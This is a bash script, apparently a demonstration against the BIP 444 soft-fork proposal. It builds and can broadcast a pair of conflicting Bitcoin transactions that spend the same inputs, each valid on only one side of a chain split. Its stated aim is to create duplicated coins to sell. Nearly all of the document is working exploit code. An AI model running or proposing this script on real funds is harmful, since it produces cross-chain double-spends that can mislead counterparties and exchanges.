#!/usr/bin/env bash
set -euo pipefail

################################################################################
# BIP 444 Airdrop Exploit - Conflicting Transaction Builder
################################################################################
#
# This script demonstrates the "duplicated spendability" vulnerability in 
# BIP 444's invalidateblock-based UASF approach.
#
# CONTEXT:
# BIP 444 proposes to retroactively invalidate blocks containing transactions 
# with data carriers > 83 bytes (i.e., OP_RETURN with > 80 bytes of data).
# This creates two diverging chains:
#
#   - LEGACY CHAIN: Accepts all transactions (including oversized OP_RETURN)
#   - BIP 444 CHAIN: Rejects transactions with OP_RETURN > 80 bytes
#
# EXPLOIT:
# This script creates a PAIR of conflicting transactions that spend the same
# UTXOs but are each valid on only one chain:
#
#   Transaction A: Contains OVERSIZED OP_RETURN (>80 bytes)
#                  → Valid on LEGACY chain
#                  → INVALID on BIP 444 chain
#
#   Transaction B: Same inputs, NO oversized OP_RETURN
#                  → Valid on BIP 444 chain  
#                  → REJECTED as double-spend on LEGACY chain (if A seen first)
#
# RESULT:
# Holders can confirm DIFFERENT spends on each chain, effectively creating
# "duplicated coins" that can be sold separately (the "airdrop").
#
################################################################################

# --- Required inputs ---
: "${SELF_SPEND_AMOUNT:?e.g. 0.001}"
: "${OP_RETURN_DATA_HEX:=426974636F696E2773206E65757472616C2E204E6F626F64792773206C6961626C652E204B6E6F74732069732061207073796F702E2034343420697320616E2061747461636B2E2044756D70696E6720343434636F696E2E}"  # 86 bytes of ASCII: "Bitcoin's neutral. Nobody's liable. Knots is a psyop. 444 is an attack. Dumping 444coin."
: "${NEW_DEST_ADDR:?address for the BIP-444-chain tx (without oversized OP_RETURN)}"

# --- Optional knobs ---
: "${FEE_REDUCTION_SATS:=81}"      # how many sats LESS fee in tx B (default: 81 bytes = smallest BIP 444-invalid OP_RETURN @ 1sat/vB)
: "${MIN_CHANGE_SATS:=330}"        # dust guard for change (≈ P2WPKH dust at ~1 sat/vB)
: "${BROADCAST_MODE:=build-only}"  # both | opreturn-only | conflict-only | build-only

need() { command -v "$1" >/dev/null 2>&1 || { echo "Missing $1"; exit 1; }; }
need jq
need bitcoin-cli
need python3

################################################################################
# Validate OP_RETURN size for BIP 444 exploit
################################################################################
OP_RETURN_BYTES=$((${#OP_RETURN_DATA_HEX} / 2))
if [ "$OP_RETURN_BYTES" -le 80 ]; then
  echo "WARNING: OP_RETURN data is only $OP_RETURN_BYTES bytes." >&2
  echo "         BIP 444 requires OP_RETURN > 80 bytes to trigger chain divergence." >&2
  echo "         This transaction will be valid on BOTH chains (no split)." >&2
  read -p "Continue anyway? (y/N) " -n 1 -r
  echo
  if [[ ! $REPLY =~ ^[Yy]$ ]]; then
    exit 1
  fi
fi

ts() { date +%s; }
workdir="${TMPDIR:-/tmp}/btctx_$(ts)"
mkdir -p "$workdir"

################################################################################
# STEP 1: Build Transaction A (LEGACY CHAIN)
# Create transaction with OVERSIZED OP_RETURN + self-spend output
################################################################################
echo "Building Transaction A (for LEGACY chain - with oversized OP_RETURN)..."
DEST_ADDR_1="$(bitcoin-cli getrawchangeaddress bech32)"
RAW1="$(bitcoin-cli -named createrawtransaction \
  inputs='[]' \
  outputs='[{"data":"'"$OP_RETURN_DATA_HEX"'"},{"'"$DEST_ADDR_1"'":'"$SELF_SPEND_AMOUNT"'}]')"

# Fund the transaction (bitcoin-cli will select inputs and add change)
# We subtract fee from output index 1 (the spendable output, not the OP_RETURN)
FUNDED1_JSON="$(bitcoin-cli -named fundrawtransaction \
  hexstring="$RAW1" \
  options='{"subtractFeeFromOutputs":[1],"replaceable":true}')"
FUNDED1_HEX="$(jq -r '.hex' <<<"$FUNDED1_JSON")"

# Sign Transaction A
SIGNED1_JSON="$(bitcoin-cli signrawtransactionwithwallet "$FUNDED1_HEX")"
SIGNED1_HEX="$(jq -r '.hex' <<<"$SIGNED1_JSON")"
echo "$SIGNED1_HEX" > "$workdir/legacy_chain_tx.hex"

# Decode Transaction A to extract inputs/outputs for building conflicting Transaction B
DEC1="$(bitcoin-cli decoderawtransaction "$SIGNED1_HEX")"
LOCKTIME="$(jq -r '.locktime' <<<"$DEC1")"
VERSION="$(jq -r '.version' <<<"$DEC1")"
INS_JSON="$(jq -c '[.vin[] | {txid:.txid, vout:.vout, sequence:.sequence}]' <<<"$DEC1")"

################################################################################
# STEP 2: Extract output structure from Transaction A
# We need to preserve the same economic value but remove the OP_RETURN
################################################################################
SPENDABLE_1="$(jq -c '[.vout[] | select(.scriptPubKey.type!="nulldata")]' <<<"$DEC1")"
if [ "$(jq -r 'length' <<<"$SPENDABLE_1")" -lt 1 ]; then
  echo "No spendable outputs in first tx - unexpected." >&2; exit 1
fi

# Identify which output is the destination vs change (heuristic: smaller = dest)
DEST_IDX_1="$(jq -r '
  if length==1 then 0
  else ( [range(0;length) as $i | {i:$i,v:.[ $i ].value}] | min_by(.v).i )
  end' <<<"$SPENDABLE_1")"
CHANGE_IDX_1="$(jq -r '
  if length==1 then null
  else ( [range(0;length) as $i | {i:$i,v:.[ $i ].value}] | max_by(.v).i )
  end' <<<"$SPENDABLE_1")"

DEST_VALUE_BTC="$(jq -r --argjson i "$DEST_IDX_1" '.[ $i ].value' <<<"$SPENDABLE_1")"

if [ "$CHANGE_IDX_1" = "null" ]; then
  CHANGE_ADDR_1="$(bitcoin-cli getrawchangeaddress bech32)"
  ORIG_CHANGE_VALUE_BTC="0.00000000"
else
  CHANGE_ADDR_1="$(jq -r --argjson i "$CHANGE_IDX_1" '.[ $i ].scriptPubKey.address // .[ $i ].scriptPubKey.addresses[0]' <<<"$SPENDABLE_1")"
  ORIG_CHANGE_VALUE_BTC="$(jq -r --argjson i "$CHANGE_IDX_1" '.[ $i ].value' <<<"$SPENDABLE_1")"
fi

################################################################################
# STEP 3: Calculate fee adjustment for Transaction B
# We REDUCE the fee to make it non-RBF-replaceable (prevents legacy nodes from 
# accepting tx B if they've already seen tx A)
################################################################################
REBATE_BTC="$(python3 - <<PY
from decimal import Decimal
print((Decimal("$FEE_REDUCTION_SATS")/Decimal(1_0000_0000)).quantize(Decimal("0.00000001")))
PY
)"

# Dust sanity check: ensure we don't create unspendable dust outputs
if [ "$CHANGE_IDX_1" = "null" ] && [ "$FEE_REDUCTION_SATS" -lt "$MIN_CHANGE_SATS" ]; then
  echo "FEE_REDUCTION_SATS ($FEE_REDUCTION_SATS) < MIN_CHANGE_SATS ($MIN_CHANGE_SATS): would create dust change. Increase FEE_REDUCTION_SATS." >&2
  exit 1
fi

NEW_CHANGE_BTC="$(python3 - <<PY
from decimal import Decimal
print((Decimal("$ORIG_CHANGE_VALUE_BTC")+Decimal("$REBATE_BTC")).quantize(Decimal("0.00000001")))
PY
)"

################################################################################
# STEP 4: Build Transaction B (BIP 444 CHAIN)
# Same inputs as A, but NO oversized OP_RETURN - send to NEW_DEST_ADDR instead
################################################################################
echo "Building Transaction B (for BIP 444 chain - without oversized OP_RETURN)..."
OUTS2_ARR="$(jq -n --arg addr1 "$NEW_DEST_ADDR" --arg v1 "$DEST_VALUE_BTC" \
  --arg chAddr "$CHANGE_ADDR_1" --arg chVal "$NEW_CHANGE_BTC" '
  if ($chVal|tonumber) > 0 then
    [ {($addr1): ($v1|tonumber)}, {($chAddr): ($chVal|tonumber)} ]
  else
    [ {($addr1): ($v1|tonumber)} ]
  end
')"

# Create raw transaction using SAME inputs as Transaction A (creating the conflict)
# but with different outputs (no OP_RETURN). Preserve locktime and sequences.
RAW2="$(bitcoin-cli createrawtransaction "$INS_JSON" "$OUTS2_ARR" "$LOCKTIME")"

# Match the version from Transaction A if possible
if bitcoin-cli help setrawtxversion >/dev/null 2>&1; then
  RAW2="$(bitcoin-cli setrawtxversion "$RAW2" "$VERSION")"
fi

# Sign Transaction B
SIGNED2_JSON="$(bitcoin-cli signrawtransactionwithwallet "$RAW2")"
SIGNED2_HEX="$(jq -r '.hex' <<<"$SIGNED2_JSON")"
echo "$SIGNED2_HEX" > "$workdir/bip444_chain_tx.hex"

################################################################################
# STEP 5: Broadcast transactions according to BROADCAST_MODE
################################################################################
txid1=""
txid2=""
case "$BROADCAST_MODE" in
  both)
    echo "Broadcasting Transaction A (legacy chain)..."
    txid1="$(bitcoin-cli sendrawtransaction "$SIGNED1_HEX" || true)"
    echo "Broadcasting Transaction B (BIP 444 chain)..."
    txid2="$(bitcoin-cli sendrawtransaction "$SIGNED2_HEX" || true)"
    ;;
  opreturn-only)
    echo "Broadcasting Transaction A only (legacy chain)..."
    txid1="$(bitcoin-cli sendrawtransaction "$SIGNED1_HEX" || true)"
    ;;
  conflict-only)
    echo "Broadcasting Transaction B only (BIP 444 chain)..."
    txid2="$(bitcoin-cli sendrawtransaction "$SIGNED2_HEX" || true)"
    ;;
  build-only)
    echo "Build-only mode: no transactions broadcast."
    ;;
  *)
    echo "Unknown BROADCAST_MODE=$BROADCAST_MODE" >&2; exit 1
    ;;
esac

################################################################################
# Summary Output
################################################################################
echo ""
echo "========================================="
echo "BIP 444 Airdrop Exploit - Transaction Pair Created"
echo "========================================="
echo ""
echo "Transaction A (LEGACY CHAIN - with oversized OP_RETURN > 80 bytes):"
echo "  File: $workdir/legacy_chain_tx.hex"
[ -n "${txid1}" ] && echo "  TXID: $txid1" || echo "  TXID: (not broadcast or rejected)"
echo ""
echo "Transaction B (BIP 444 CHAIN - without oversized OP_RETURN):"
echo "  File: $workdir/bip444_chain_tx.hex"
[ -n "${txid2}" ] && echo "  TXID: $txid2" || echo "  TXID: (not broadcast or rejected)"
echo ""
echo "HOW THE EXPLOIT WORKS:"
echo "----------------------"
echo "1. Transaction A will be accepted by legacy nodes (allows oversized OP_RETURN)"
echo "2. Transaction B will be accepted by BIP 444 nodes (rejects oversized OP_RETURN)"
echo "3. Both transactions spend the SAME inputs but send to DIFFERENT outputs"
echo "4. If both chains mine their respective txs, you've spent the same coins twice"
echo "5. You can liquidate the BIP 444 coins separately = 'airdrop' value"
echo ""
echo "NOTE: Transaction B has LOWER fee (by $FEE_REDUCTION_SATS sats) so it will NOT"
echo "      replace Transaction A under BIP125 RBF. Peers that saw A first will reject B."
echo ""
echo "ECONOMIC IMPACT:"
echo "----------------"
echo "Because the legacy chain accepts MORE transaction types (superset), it will"
echo "capture more fee revenue, creating a strong economic disincentive for miners"
echo "to switch to BIP 444. The BIP 444 chain will likely remain the lighter chain"
echo "(less cumulative PoW), making this duplicated spendability exploit viable."
echo ""
echo "For more details, see README.md and https://github.com/bitcoin/bips/pull/2017"
echo ""
